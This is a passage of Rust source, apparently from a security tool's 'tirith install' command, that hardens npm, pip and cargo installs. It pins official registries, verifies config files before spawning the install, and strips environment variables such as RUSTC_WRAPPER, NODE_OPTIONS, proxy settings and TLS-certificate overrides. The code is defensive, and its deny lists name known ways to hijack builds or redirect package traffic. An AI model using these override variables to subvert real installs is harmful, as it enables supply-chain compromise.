        std::io::Error::other(format!("cannot validate OS-derived {label}: {error}"))
    })?;
    let sanitized = tirith_core::trusted_child::sanitized_path(
        &joined,
        &trusted_install_denied_roots(additional_denied_roots),
    );
    if sanitized.is_empty() {
        return Err(std::io::Error::other(format!(
            "OS-derived {label} {} is inside an untrusted root or has an unsafe ownership hierarchy",
            path.display()
        )));
    }
    Ok(())
}

#[cfg(unix)]
fn trusted_account_home() -> std::io::Result<PathBuf> {
    use std::ffi::CStr;
    use std::os::unix::ffi::OsStrExt as _;

    const FALLBACK_BUFFER_BYTES: usize = 16 * 1024;
    const MAX_BUFFER_BYTES: usize = 1024 * 1024;

    // SAFETY: sysconf and geteuid take no pointers and have no preconditions.
    let suggested = unsafe { libc::sysconf(libc::_SC_GETPW_R_SIZE_MAX) };
    let mut capacity = if suggested > 0 {
        usize::try_from(suggested)
            .unwrap_or(FALLBACK_BUFFER_BYTES)
            .clamp(FALLBACK_BUFFER_BYTES, MAX_BUFFER_BYTES)
    } else {
        FALLBACK_BUFFER_BYTES
    };
    // SAFETY: geteuid has no preconditions and returns the process effective UID.
    let effective_uid = unsafe { libc::geteuid() };

    loop {
        let mut record = std::mem::MaybeUninit::<libc::passwd>::uninit();
        let mut result = std::ptr::null_mut();
        let mut buffer = vec![0_u8; capacity];
        // SAFETY: `record`, `result`, and the writable buffer live for the call;
        // getpwuid_r writes at most `buffer.len()` bytes and initializes record
        // on success when it returns a non-null result pointer.
        let status = unsafe {
            libc::getpwuid_r(
                effective_uid,
                record.as_mut_ptr(),
                buffer.as_mut_ptr().cast(),
                buffer.len(),
                &mut result,
            )
        };
        if status == libc::ERANGE && capacity < MAX_BUFFER_BYTES {
            capacity = capacity.saturating_mul(2).min(MAX_BUFFER_BYTES);
            continue;
        }
        if status != 0 {
            return Err(std::io::Error::new(
                std::io::Error::from_raw_os_error(status).kind(),
                format!("cannot resolve the effective user's home directory: OS error {status}"),
            ));
        }
        if result.is_null() {
            return Err(std::io::Error::new(
                std::io::ErrorKind::NotFound,
                "the effective user has no account database entry",
            ));
        }
        // SAFETY: a successful non-null getpwuid_r result initializes record,
        // and pw_dir points into `buffer`, which is still alive here.
        let record = unsafe { record.assume_init() };
        if record.pw_dir.is_null() {
            return Err(std::io::Error::other(
                "the effective user's account entry has no home directory",
            ));
        }
        // SAFETY: POSIX guarantees pw_dir is NUL-terminated on successful lookup.
        let home_bytes = unsafe { CStr::from_ptr(record.pw_dir) }.to_bytes();
        if home_bytes.is_empty() {
            return Err(std::io::Error::other(
                "the effective user's account entry has an empty home directory",
            ));
        }
        return canonical_trusted_account_path(Path::new(OsStr::from_bytes(home_bytes)), "home");
    }
}

#[cfg(windows)]
fn trusted_account_home() -> std::io::Result<PathBuf> {
    trusted_known_folder(
        &windows::Win32::UI::Shell::FOLDERID_Profile,
        "user profile directory",
    )
}

#[cfg(not(any(unix, windows)))]
fn trusted_account_home() -> std::io::Result<PathBuf> {
    Err(std::io::Error::new(
        std::io::ErrorKind::Unsupported,
        "OS account-home lookup is unsupported on this platform",
    ))
}

#[cfg(unix)]
fn canonical_trusted_account_path(path: &Path, label: &str) -> std::io::Result<PathBuf> {
    validate_absolute_directory(path, label)?;
    let canonical = std::fs::canonicalize(path).map_err(|error| {
        std::io::Error::new(
            error.kind(),
            format!(
                "cannot canonicalize OS-derived {label} path {}: {error}",
                path.display()
            ),
        )
    })?;
    validate_absolute_directory(&canonical, label)?;
    ensure_trusted_install_directory(&canonical, label, &[])?;
    Ok(canonical)
}

fn validate_absolute_directory(path: &Path, label: &str) -> std::io::Result<PathBuf> {
    if path.as_os_str().is_empty() || !path.is_absolute() {
        return Err(std::io::Error::other(format!(
            "OS-derived {label} path is empty or relative"
        )));
    }
    if !std::fs::metadata(path)?.is_dir() {
        return Err(std::io::Error::other(format!(
            "OS-derived {label} path {} is not a directory",
            path.display()
        )));
    }
    Ok(path.to_path_buf())
}

#[cfg(unix)]
fn trusted_install_tempdir(base: &Path) -> std::io::Result<tempfile::TempDir> {
    use std::os::unix::fs::MetadataExt as _;

    let base = std::fs::canonicalize(base)?;
    let metadata = std::fs::metadata(&base)?;
    if !metadata.is_dir() {
        return Err(std::io::Error::other(format!(
            "trusted install temporary base {} is not a directory",
            base.display()
        )));
    }
    // SAFETY: geteuid has no preconditions and returns the process effective UID.
    let effective_uid = unsafe { libc::geteuid() };
    let mode = metadata.mode();
    let writable_by_others = mode & 0o022 != 0;
    let sticky = mode & 0o1000 != 0;
    if metadata.uid() != 0 && metadata.uid() != effective_uid {
        return Err(std::io::Error::other(format!(
            "trusted install temporary base {} has an unexpected owner",
            base.display()
        )));
    }
    if writable_by_others && !sticky {
        return Err(std::io::Error::other(format!(
            "trusted install temporary base {} is writable without the sticky bit",
            base.display()
        )));
    }
    tempfile::Builder::new()
        .prefix("tirith-install-runtime-")
        .tempdir_in(base)
}

#[cfg(windows)]
fn trusted_install_tempdir(base: &Path) -> std::io::Result<tempfile::TempDir> {
    tempfile::Builder::new()
        .prefix("tirith-install-runtime-")
        .tempdir_in(base)
}

#[cfg(windows)]
fn trusted_known_folder(folder: &windows::core::GUID, label: &str) -> std::io::Result<PathBuf> {
    use std::os::windows::ffi::OsStringExt as _;
    use windows::Win32::System::Com::CoTaskMemFree;
    use windows::Win32::UI::Shell::{SHGetKnownFolderPath, KF_FLAG_DEFAULT};

    // SAFETY: the folder ID is valid, the current-process token is requested,
    // and Windows owns the returned NUL-terminated allocation until it is freed.
    let raw = unsafe { SHGetKnownFolderPath(folder, KF_FLAG_DEFAULT, None) }
        .map_err(|error| std::io::Error::other(format!("cannot resolve {label}: {error}")))?;
    // SAFETY: SHGetKnownFolderPath returned a valid NUL-terminated allocation.
    let value = std::ffi::OsString::from_wide(unsafe { raw.as_wide() });
    // SAFETY: SHGetKnownFolderPath allocates with the COM task allocator and
    // transfers exactly one ownership reference to the caller.
    unsafe { CoTaskMemFree(Some(raw.as_ptr().cast())) };
    // Preserve the exact Win32 path spelling returned by the Known Folder API;
    // `std::fs::canonicalize` would add a `\\?\` prefix that some package
    // managers do not accept in HOME/APPDATA-style environment variables.
    validate_absolute_directory(Path::new(&value), label)
}

#[cfg(windows)]
fn trusted_windows_directories() -> std::io::Result<(PathBuf, PathBuf)> {
    use std::os::windows::ffi::OsStringExt as _;
    use windows::Win32::System::SystemInformation::{GetSystemDirectoryW, GetWindowsDirectoryW};

    fn resolve(
        getter: unsafe fn(Option<&mut [u16]>) -> u32,
        label: &str,
    ) -> std::io::Result<PathBuf> {
        let mut buffer = vec![0_u16; 32 * 1024];
        // SAFETY: the Win32 getter writes no more than the provided slice and
        // returns the number of UTF-16 code units excluding the trailing NUL.
        let length = unsafe { getter(Some(&mut buffer)) } as usize;
        if length == 0 || length >= buffer.len() {
            return Err(std::io::Error::other(format!(
                "cannot resolve the OS {label} directory"
            )));
        }
        validate_absolute_directory(
            Path::new(&std::ffi::OsString::from_wide(&buffer[..length])),
            label,
        )
    }

    Ok((
        resolve(GetWindowsDirectoryW, "Windows")?,
        resolve(GetSystemDirectoryW, "system")?,
    ))
}

/// Source-selection state approved together with one install plan. npm and pip
/// receive explicit official-registry configuration and disposable caches;
/// cargo registry installs additionally run outside the project configuration
/// tree. Project config paths that can still affect npm/cargo are fingerprinted
/// (including absence) and revalidated immediately before spawn.
#[derive(Debug)]
struct InstallSourceBinding {
    manager: PackageManager,
    source_configs: Vec<CapturedSourceConfig>,
    isolated: Option<tempfile::TempDir>,
    // Declared after `isolated` so the nested source directory is removed
    // before its parent private runtime directory during normal field drop.
    execution_environment: Option<TrustedInstallEnvironment>,
    configuration_issue: Option<String>,
    npm_project_manifest_gap: Option<InstallCoverageGap>,
    npm_scopes: Vec<String>,
    cargo_isolated_cwd: bool,
    cargo_install_root: Option<OsString>,
}

impl InstallSourceBinding {
    #[cfg(test)]
    fn capture(
        manager: PackageManager,
        cwd: Option<&Path>,
        args: &[String],
    ) -> std::io::Result<Self> {
        Self::capture_inner(manager, cwd, args, true, None)
    }

    fn capture_for_execution(
        manager: PackageManager,
        cwd: Option<&Path>,
        args: &[String],
        executable: &InstallExecutableBinding,
    ) -> std::io::Result<Self> {
        Self::capture_inner(manager, cwd, args, true, Some(executable))
    }

    fn capture_analysis_only(
        manager: PackageManager,
        cwd: Option<&Path>,
        args: &[String],
    ) -> std::io::Result<Self> {
        Self::capture_inner(manager, cwd, args, false, None)
    }

    fn capture_inner(
        manager: PackageManager,
        cwd: Option<&Path>,
        args: &[String],
        bind_execution: bool,
        executable: Option<&InstallExecutableBinding>,
    ) -> std::io::Result<Self> {
        let execution_environment = bind_execution
            .then(|| TrustedInstallEnvironment::capture(executable))
            .transpose()?;
        let mut candidate_paths = match manager {
            PackageManager::Npm => {
                let mut paths = configuration_candidates(cwd, Path::new(".npmrc"));
                paths.extend(configuration_candidates(cwd, Path::new("package.json")));
                for prefix in npm_prefix_roots(args, cwd) {
                    paths.extend(configuration_candidates_for_path(
                        &prefix,
                        Path::new(".npmrc"),
                    ));
                    paths.extend(configuration_candidates_for_path(
                        &prefix,
                        Path::new("package.json"),
                    ));
                }
                paths
            }
            PackageManager::Cargo => {
                let mut paths = configuration_candidates(cwd, Path::new(".cargo/config.toml"));
                paths.extend(configuration_candidates(cwd, Path::new(".cargo/config")));
                paths
            }
            _ => Vec::new(),
        };
        candidate_paths.sort();
        candidate_paths.dedup();

        let mut source_configs = Vec::with_capacity(candidate_paths.len().saturating_add(3));
        let mut configuration_issue = None;
        let mut npm_project_manifest_gap = None;
        let mut npm_scopes = Vec::new();
        for path in candidate_paths {
            let path_label = path.display().to_string();
            let is_npm_config =
                manager == PackageManager::Npm && path.file_name() == Some(OsStr::new(".npmrc"));
            let is_npm_manifest = manager == PackageManager::Npm
                && path.file_name() == Some(OsStr::new("package.json"));
            let (snapshot, content) = CapturedSourceConfig::capture(path)?;
            if configuration_issue.is_none() {
                configuration_issue = content
                    .as_deref()
                    .and_then(|content| match manager {
                        PackageManager::Npm if is_npm_config => npm_config_source_issue(content),
                        PackageManager::Cargo => cargo_config_source_issue(content),
                        _ => None,
                    })
                    .map(|reason| format!("{path_label}: {reason}"));
            }
            if is_npm_config {
                if let Some(content) = content.as_deref() {
                    npm_scopes.extend(npm_registry_scopes(content));
                }
            }
            if npm_project_manifest_gap.is_none() && is_npm_manifest {
                if let Some(content) = content.as_deref() {
                    npm_project_manifest_gap =
                        install_txn::captured_npm_project_manifest_coverage_gap(
                            &snapshot.requested_path,
                            content,
                            args,
                        );
                }
            }
            source_configs.push(snapshot);
        }

        let isolated = match (manager, execution_environment.as_ref()) {
            (PackageManager::Npm | PackageManager::Cargo, Some(environment)) => {
                let directory = tempfile::Builder::new()
                    .prefix("tirith-install-source-")
                    .tempdir_in(environment.private_temp.path())?;
                if manager == PackageManager::Npm {
                    std::fs::write(
                        directory.path().join("npm-user.npmrc"),
                        "registry=https://registry.npmjs.org/\npackage-lock=false\n",
                    )?;
                    std::fs::write(
                        directory.path().join("npm-global.npmrc"),
                        "registry=https://registry.npmjs.org/\n",
                    )?;
                    // These disposable files are source-affecting inputs too.
                    // Bind their identity so a same-user replacement between
                    // analysis and spawn is rejected like project config drift.
                    for name in ["npm-user.npmrc", "npm-global.npmrc"] {
                        let (snapshot, _) =
                            CapturedSourceConfig::capture(directory.path().join(name))?;
                        source_configs.push(snapshot);
                    }
                } else {
                    std::fs::create_dir(directory.path().join("cargo-home"))?;
                    std::fs::create_dir(directory.path().join("cargo-work"))?;
                }
                Some(directory)
            }
            _ => None,
        };

        npm_scopes.extend(args.iter().filter_map(|argument| {
            let slash = argument.strip_prefix('@')?.find('/')?;
            let scope = &argument[..slash.saturating_add(1)];
            (!scope.is_empty()).then(|| scope.to_ascii_lowercase())
        }));
        npm_scopes.sort();
        npm_scopes.dedup();

        let cargo_isolated_cwd = bind_execution
            && manager == PackageManager::Cargo
            && !cargo_args_require_original_cwd(args);
        let cargo_install_root = if manager == PackageManager::Cargo {
            execution_environment
                .as_ref()
                .map(|environment| environment.account_home.join(".cargo").into_os_string())
        } else {
            None
        };

        Ok(Self {
            manager,
            execution_environment,
            source_configs,
            isolated,
            configuration_issue,
            npm_project_manifest_gap,
            npm_scopes,
            cargo_isolated_cwd,
            cargo_install_root,
        })
    }

    fn configuration_issue(&self) -> Option<&str> {
        self.configuration_issue.as_deref()
    }

    fn npm_project_manifest_gap(&self) -> Option<&InstallCoverageGap> {
        self.npm_project_manifest_gap.as_ref()
    }

    fn verify(&self) -> std::io::Result<()> {
        for config in &self.source_configs {
            config.verify()?;
        }
        Ok(())
    }

    fn configure_command(&self, command: &mut Command) {
        // The package-manager executable is content-bound immediately before
        // spawn, but loaders, interpreters, and build tools inspect arbitrary
        // environment variables before or during an install. Start empty and
        // re-add only operational values whose semantics are intentionally
        // supported; a denylist cannot enumerate future build-tool hooks.
        let trusted = self
            .execution_environment
            .as_ref()
            .expect("a real install runner must own a bound execution environment");
        configure_minimal_execution_environment(command, trusted);
        if matches!(
            self.manager,
            PackageManager::Npm | PackageManager::Pip | PackageManager::Cargo
        ) {
            remove_matching_environment(command, is_transport_override_environment);
        }
        match self.manager {
            PackageManager::Npm => {
                let isolated = self
                    .isolated
                    .as_ref()
                    .expect("npm source binding must own disposable configuration");
                remove_matching_environment(command, is_npm_runtime_override_environment);
                command
                    .env("NPM_CONFIG_REGISTRY", "https://registry.npmjs.org/")
                    .env(
                        "NPM_CONFIG_USERCONFIG",
                        isolated.path().join("npm-user.npmrc"),
                    )
                    .env(
                        "NPM_CONFIG_GLOBALCONFIG",
                        isolated.path().join("npm-global.npmrc"),
                    )
                    .env("NPM_CONFIG_CACHE", isolated.path().join("npm-cache"))
                    .env("NPM_CONFIG_PACKAGE_LOCK", "false")
                    .env("NPM_CONFIG_SHRINKWRAP", "false")
                    .env("NPM_CONFIG_OFFLINE", "false")
                    .env("NPM_CONFIG_PREFER_ONLINE", "true");
                for scope in &self.npm_scopes {
                    command.env(
                        format!("npm_config_{scope}:registry"),
                        "https://registry.npmjs.org/",
                    );
                }
            }
            PackageManager::Pip => {
                remove_matching_environment(command, |name| {
                    os_name_starts_with_ignore_ascii_case(name, "pip_")
                });
                command
                    // pip treats PIP_CONFIG_FILE=os.devnull as an explicit
                    // request to skip global, user, and site configuration.
                    // This prevents additive settings such as
                    // extra-index-url from surviving beneath our official
                    // index environment binding.
                    .env("PIP_CONFIG_FILE", null_device_path())
                    .env("PIP_INDEX_URL", "https://pypi.org/simple")
                    .env("PIP_NO_INDEX", "false")
                    .env("PIP_NO_CACHE_DIR", "true")
                    .env("PIP_DISABLE_PIP_VERSION_CHECK", "true");
            }
            PackageManager::Cargo => {
                let isolated = self
                    .isolated
                    .as_ref()
                    .expect("cargo source binding must own a disposable home");
                scrub_cargo_runtime_environment(command);
                remove_matching_environment(command, |name| {
                    os_name_starts_with_ignore_ascii_case(name, "cargo_registry_")
                        || os_name_starts_with_ignore_ascii_case(name, "cargo_registries_")
                        || os_name_starts_with_ignore_ascii_case(name, "cargo_source_")
                        || os_name_eq_ignore_ascii_case(name, "cargo_home")
                });
                command
                    .env("CARGO_HOME", isolated.path().join("cargo-home"))
                    .env("CARGO_REGISTRY_DEFAULT", "crates-io")
                    .env(
                        "CARGO_REGISTRIES_CRATES_IO_INDEX",
                        "sparse+https://index.crates.io/",
                    );
                if let Some(root) = &self.cargo_install_root {
                    command.env("CARGO_INSTALL_ROOT", root);
                }
                if self.cargo_isolated_cwd {
                    command.current_dir(isolated.path().join("cargo-work"));
                }
            }
            _ => {}
        }
    }
}

fn configure_minimal_execution_environment(
    command: &mut Command,
    trusted: &TrustedInstallEnvironment,
) {
    // The exact environment snapshot was captured before approval. Do not
    // reread PATH, locale, profile, temp, or Windows selector variables here:
    // all command configuration after this point uses the bound snapshot.
    trusted.apply(command);

    // CPython can otherwise import a user-site `sitecustomize.py` before pip's
    // own configuration is evaluated. Unknown PYTHON* switches are ignored by
    // older interpreters, so these are safe defense-in-depth across versions.
    command
        .env("PYTHONNOUSERSITE", "1")
        .env("PYTHONSAFEPATH", "1");
}

fn remove_matching_environment(command: &mut Command, predicate: impl Fn(&OsStr) -> bool) {
    let explicit_names = command
        .get_envs()
        .filter_map(|(name, _)| predicate(name).then_some(name.to_os_string()))
        .collect::<Vec<_>>();
    for name in explicit_names {
        command.env_remove(name);
    }
}

fn scrub_cargo_runtime_environment(command: &mut Command) {
    const EXACT_OVERRIDES: &[&str] = &[
        "RUSTC",
        "RUSTDOC",
        "RUSTC_WRAPPER",
        "RUSTC_WORKSPACE_WRAPPER",
        "RUSTFLAGS",
        "RUSTDOCFLAGS",
        "CARGO_ENCODED_RUSTFLAGS",
        "CARGO_ENCODED_RUSTDOCFLAGS",
    ];

    // Record deterministic removals even when a variable is absent from this
    // process. Lowercase spellings matter on case-insensitive platforms and
    // also make the intended boundary explicit in command-level tests.
    for name in EXACT_OVERRIDES {
        command.env_remove(name);
        command.env_remove(name.to_ascii_lowercase());
    }
    remove_matching_environment(command, is_cargo_runtime_override_environment);
}

fn os_name_starts_with_ignore_ascii_case(name: &OsStr, prefix: &str) -> bool {
    name.to_str()
        .and_then(|name| name.get(..prefix.len()))
        .is_some_and(|head| head.eq_ignore_ascii_case(prefix))
}

fn os_name_eq_ignore_ascii_case(name: &OsStr, expected: &str) -> bool {
    name.to_str()
        .is_some_and(|name| name.eq_ignore_ascii_case(expected))
}

fn is_npm_runtime_override_environment(name: &OsStr) -> bool {
    os_name_starts_with_ignore_ascii_case(name, "npm_config_")
        || os_name_eq_ignore_ascii_case(name, "node_options")
        || os_name_eq_ignore_ascii_case(name, "node_path")
}

fn is_cargo_runtime_override_environment(name: &OsStr) -> bool {
    let Some(name) = name.to_str() else {
        return false;
    };
    let upper = name.to_ascii_uppercase();
    upper.starts_with("CARGO_BUILD_")
        || upper.starts_with("CARGO_TARGET_")
        || upper.starts_with("RUSTUP_")
        || matches!(
            upper.as_str(),
            "RUSTC"
                | "RUSTDOC"
                | "RUSTC_WRAPPER"
                | "RUSTC_WORKSPACE_WRAPPER"
                | "RUSTFLAGS"
                | "RUSTDOCFLAGS"
                | "CARGO_ENCODED_RUSTFLAGS"
                | "CARGO_ENCODED_RUSTDOCFLAGS"
        )
}

fn is_transport_override_environment(name: &OsStr) -> bool {
    let Some(name) = name.to_str() else {
        return false;
    };
    let upper = name.to_ascii_uppercase();
    upper.starts_with("CARGO_HTTP_")
        || matches!(
            upper.as_str(),
            "HTTP_PROXY"
                | "HTTPS_PROXY"
                | "ALL_PROXY"
                | "NO_PROXY"
                | "SSL_CERT_FILE"
                | "SSL_CERT_DIR"
                | "REQUESTS_CA_BUNDLE"
                | "CURL_CA_BUNDLE"
                | "NODE_EXTRA_CA_CERTS"
                | "NODE_TLS_REJECT_UNAUTHORIZED"
        )
}

fn null_device_path() -> &'static str {
    if cfg!(windows) {
        // pip compares PIP_CONFIG_FILE byte-for-byte with Python's
        // `os.devnull` sentinel before deciding to skip every config file.
        // CPython reports lowercase `nul` on Windows; `NUL` opens the same
        // device but does not trigger pip's case-sensitive sentinel branch.
        "nul"
    } else {
        "/dev/null"
    }
}

fn npm_registry_scopes(content: &str) -> Vec<String> {
    content
        .strip_prefix('\u{feff}')
        .unwrap_or(content)
        .lines()
        .filter_map(|line| {
            let line = line.trim();
            if line.is_empty() || line.starts_with('#') || line.starts_with(';') {
                return None;
            }
            let (key, _) = line.split_once('=')?;
            let key = npm_ini_normalize_key(key);
            let scope = key.strip_suffix(":registry")?.to_string();
            (scope.starts_with('@') && scope.len() > 1).then_some(scope)
        })
        .collect()
}

fn npm_prefix_roots(args: &[String], cwd: Option<&Path>) -> Vec<PathBuf> {
    let base = cwd
        .map(Path::to_path_buf)
        .or_else(|| std::env::current_dir().ok());
    let mut roots = Vec::new();
    let mut index = 0;
    while index < args.len() {
        let value = if args[index] == "--prefix" {
            index = index.saturating_add(1);
            args.get(index).map(String::as_str)
        } else {
            args[index].strip_prefix("--prefix=")
        };
        if let Some(value) = value.filter(|value| !value.is_empty()) {
            let path = PathBuf::from(value);
            roots.push(if path.is_absolute() {
                path
            } else if let Some(base) = &base {
                base.join(path)
            } else {
                path
            });
        }
        index = index.saturating_add(1);
    }
    roots
}

fn cargo_args_require_original_cwd(args: &[String]) -> bool {
    // Relative output-only paths are absolutized before this decision, so they
    // do not need access to project configuration. Only input-bearing forms
    // retain cwd, and both are explicit coverage gaps in the core planner.
    const PATH_FLAGS: &[&str] = &["--path", "--config"];
    args.iter().any(|argument| {
        PATH_FLAGS.contains(&argument.as_str())
            || PATH_FLAGS
                .iter()
                .any(|flag| argument.starts_with(&format!("{flag}=")))
    })
}

fn bind_cargo_output_paths(args: &[String], cwd: &Path) -> Result<Vec<String>, String> {
    const OUTPUT_FLAGS: &[&str] = &["--root", "--target-dir"];

    let mut bound = Vec::with_capacity(args.len());
    let mut index = 0;
    while index < args.len() {
        let argument = &args[index];
        if argument == "--" {
            bound.extend(args[index..].iter().cloned());
            break;
        }
        if OUTPUT_FLAGS.contains(&argument.as_str()) {
            bound.push(argument.clone());
            if let Some(value) = args.get(index.saturating_add(1)) {
                bound.push(bind_cargo_output_path_value(argument, value, cwd)?);
                index = index.saturating_add(2);
            } else {
                // Preserve the missing value so the core coverage parser emits
                // its typed MissingArgumentValue gap.
                index = index.saturating_add(1);
            }
            continue;
        }
        if let Some((flag, value)) = argument.split_once('=') {
            if OUTPUT_FLAGS.contains(&flag) {
                let value = bind_cargo_output_path_value(flag, value, cwd)?;
                bound.push(format!("{flag}={value}"));
                index = index.saturating_add(1);
                continue;
            }
        }
        bound.push(argument.clone());
        index = index.saturating_add(1);
    }
    Ok(bound)
}

fn bind_cargo_output_path_value(flag: &str, value: &str, cwd: &Path) -> Result<String, String> {
    if value.is_empty() {
        return Ok(String::new());
    }
    let value_path = Path::new(value);
    let bound = if value_path.is_absolute() {
        value_path.to_path_buf()
    } else {
        cwd.join(value_path)
    };
    bound.into_os_string().into_string().map_err(|_| {
        format!(
            "{flag} cannot be safely bound to the current directory because the absolute path is not valid UTF-8"
        )
    })
}

/// Entry point for `tirith install`. `source` selects the install kind; `args`
/// are the package list / flags (or the URL for the `url` form).
#[allow(clippy::too_many_arguments)]
pub fn run(
    source: InstallSource,
    args: &[String],
    online: bool,
    offline: bool,
    json: bool,
    yes: bool,
    no_exec: bool,
    sha256: Option<String>,
) -> i32 {
    // A tirith-owned flag placed AFTER <source> lands in the package-manager args
    // (trailing_var_arg), not parsed by tirith — a safety footgun (e.g. a
    // misplaced `--no-exec` would STILL run the real install). Guarded flags are
    // tirith-owned options no package manager interprets, so finding one trailing
    // is a hard error. `--offline`/`--format`/`--json` are NOT guarded (legitimate
    // package-manager flags).
    const MISPLACED_TIRITH_FLAGS: &[&str] = &["--no-exec", "--online", "--yes"];
    if let Some(flag) = args
        .iter()
        .find(|a| MISPLACED_TIRITH_FLAGS.contains(&a.as_str()))
    {
        eprintln!(
            "tirith install: `{flag}` is a tirith option and must come before \
             the <source> argument (e.g. `tirith install {flag} npm \
             <package>`). After <source>, arguments go to the package manager \
             — a misplaced `{flag}` would not affect tirith."
        );
        return 2;
    }
    match source.package_manager() {
        Some(manager) => run_package_manager(manager, args, online, offline, json, yes, no_exec),
        None => run_url(args, online, offline, json, no_exec, sha256),
    }
}

// package-manager form: npm / pip / cargo

/// Exact, owned inputs for one typed `tirith install` transition.
///
/// The envelope carries the manager argv as a shell action so the Web3 grammar
/// still contributes what it can derive; `boundary_effects` states what the
/// TRANSITION itself does, which the argv grammar cannot tell you. Both feed one
/// task authorization; nothing here re-implements effect inference.
///
/// The two transitions deliberately carry DIFFERENT effects. Analysis reaches a
/// registry and nothing else: it installs nothing and writes nothing, so
/// claiming an install effect there would refuse a read-only operation. The
/// spawn is where the package is actually installed onto the disk. An operator
/// who denies only `package_install` therefore keeps their analysis and loses
/// the execution, which is the useful posture and would be unreachable if both
/// gates asked the same question. Keeping the envelope and effects owned lets
/// preparation and consumption independently reconstruct the exact same
/// [`tirith_core::task_boundary::BoundaryOperation`] without a self-reference.
struct InstallBoundaryBinding {
    boundary: tirith_core::task_boundary::OwnedBoundary,
    envelope: tirith_core::task::TaskEnvelopeInput,
    boundary_effects: std::collections::BTreeSet<tirith_core::effects::CommandEffectKind>,
}

const PACKAGE_MANAGER_NETWORK_EFFECTS: &[tirith_core::effects::CommandEffectKind] =
    &[tirith_core::effects::CommandEffectKind::NetworkEgress];
const PACKAGE_MANAGER_EXECUTION_EFFECTS: &[tirith_core::effects::CommandEffectKind] = &[
    tirith_core::effects::CommandEffectKind::PackageInstall,
    tirith_core::effects::CommandEffectKind::NetworkEgress,
    tirith_core::effects::CommandEffectKind::FilesystemWrite,
];

impl InstallBoundaryBinding {
    fn from_argv(
        boundary: tirith_core::task_boundary::OwnedBoundary,
        argv: &InstallArgv,
        boundary_effects: &[tirith_core::effects::CommandEffectKind],
    ) -> Self {
        Self {
            boundary,
            envelope: tirith_core::task_boundary::shell_envelope(&argv.display()),
            boundary_effects: boundary_effects.iter().copied().collect(),
        }
    }

    fn from_execution(argv: &InstallArgv, executable_sha256: Option<&str>) -> Self {
        let mut binding = Self::from_argv(
            tirith_core::task_boundary::OwnedBoundary::PackageManagerExecution,
            argv,
            PACKAGE_MANAGER_EXECUTION_EFFECTS,
        );
        let projection = serde_json::json!({
            "binding_version": 1,
            "manager_argv": {
                "program": &argv.program,
                "args": &argv.args,
            },
            "executable_sha256": executable_sha256,
        });
        let digest =
            Sha256::digest(tirith_core::audit::canonical_json_for_hash(&projection).as_bytes());
        binding.envelope.sources[0].content = format!(
            "tirith-package-manager-execution:v1:sha256:{}",
            digest
                .iter()
                .map(|byte| format!("{byte:02x}"))
                .collect::<String>()
        );
        binding
    }

    /// Bind one exact registry request in addition to the complete package-
    /// manager argv. The task envelope's source contains only a domain-
    /// separated digest, so receipt projections bind the selected
    /// ecosystem/name/version without exposing another copy of package input.
    fn from_registry_request(
        argv: &InstallArgv,
        ecosystem: Ecosystem,
        name: &str,
        version: &str,
    ) -> Self {
        let mut binding = Self::from_argv(
            tirith_core::task_boundary::OwnedBoundary::PackageManagerNetwork,
            argv,
            PACKAGE_MANAGER_NETWORK_EFFECTS,
        );
        let projection = serde_json::json!({
            "binding_version": 1,
            "manager_argv": {
                "program": &argv.program,
                "args": &argv.args,
            },
            "registry_request": {
                "ecosystem": ecosystem.to_string(),
                "name": name,
                "version": version,
            },
        });
        let digest =
            Sha256::digest(tirith_core::audit::canonical_json_for_hash(&projection).as_bytes());
        binding.envelope.sources[0].content = format!(
            "tirith-package-manager-registry-request:v1:sha256:{}",
            digest
                .iter()
                .map(|byte| format!("{byte:02x}"))
                .collect::<String>()
        );
        binding
    }

    /// Bind a registry name-existence request without pretending that an
    /// unpinned install selected any particular version. This is deliberately a
    /// different domain from [`Self::from_registry_request`], so an exact-version
    /// authorization cannot be relabelled as a name-only lookup (or vice versa).
    fn from_registry_name_request(argv: &InstallArgv, ecosystem: Ecosystem, name: &str) -> Self {
        let mut binding = Self::from_argv(
            tirith_core::task_boundary::OwnedBoundary::PackageManagerNetwork,
            argv,
            PACKAGE_MANAGER_NETWORK_EFFECTS,
        );
        let projection = serde_json::json!({
            "binding_version": 1,
            "manager_argv": {
                "program": &argv.program,
                "args": &argv.args,
            },
            "registry_request": {
                "kind": "name_only",
                "ecosystem": ecosystem.to_string(),
                "name": name,
            },
        });
        let digest =
            Sha256::digest(tirith_core::audit::canonical_json_for_hash(&projection).as_bytes());
        binding.envelope.sources[0].content = format!(
            "tirith-package-manager-registry-name-request:v1:sha256:{}",
            digest
                .iter()
                .map(|byte| format!("{byte:02x}"))
                .collect::<String>()
        );
        binding
    }

    fn operation(&self) -> tirith_core::task_boundary::BoundaryOperation<'_> {
        tirith_core::task_boundary::BoundaryOperation {
            boundary: self.boundary,
            envelope: &self.envelope,
            adapter: tirith_core::task::IngressAdapter::Unattributed,
            boundary_effects: self.boundary_effects.clone(),
        }
    }
}

fn prepare_local_install_authorization<B: tirith_core::task_boundary::BoundaryMarker>(
    binding: &InstallBoundaryBinding,
    policy: &Policy,
) -> Result<
    tirith_core::task_boundary::PendingBoundaryAuthorization<B>,
    tirith_core::task_boundary::BoundaryAuthorizationError,
> {
    let authorization =
        tirith_core::task_boundary::prepare_locally_derived_boundary_authorization::<B>(
            &binding.operation(),
            &policy.task_gate,
            &tirith_core::task_analysis::TaskAnalysisContext::default(),
        );
    let assessment = match &authorization {
        Ok(pending) => Some(pending.assessment()),
        Err(error) => error.assessment(),
    };
    if let Some(assessment) = assessment {
        if let Err(error) = tirith_core::audit::log_task_boundary_assessment(assessment) {
            tirith_core::audit::audit_diagnostic(format!(
                "task-boundary audit append failed: {error}"
            ));
        }
    }
    authorization
}

/// Report a task-authorization refusal. `before` names the irreversible step
/// that did not happen, in the caller's own words, because the two forms of
/// `tirith install` reach different ones.
///
/// Written to stderr even under `--json`, matching the other pre-transition
/// refusals. Callers that already hold a plan separately preserve the normal
/// structured stdout envelope.
fn report_install_authorization_refusal(
    boundary: tirith_core::task_boundary::OwnedBoundary,
    error: &tirith_core::task_boundary::BoundaryAuthorizationError,
    before: &str,
    compiled: &tirith_core::redact::CompiledCustomPatterns,
) -> i32 {
    let reason = error
        .assessment()
        .and_then(|assessment| assessment.refusal(false))
        .map(str::to_owned)
        .unwrap_or_else(|| error.to_string());
    eprintln!(
        "tirith install: task gate refused at the {} boundary before {}: {}",
        boundary.token(),
        before,
        tirith_core::output::sanitize_human_field_with_compiled(&reason, compiled),
    );
    1
}

struct PreparedPackageManagerExecution {
    binding: InstallBoundaryBinding,
    authorization: tirith_core::task_boundary::PendingBoundaryAuthorization<
        tirith_core::task_boundary::PackageManagerExecutionBoundary,
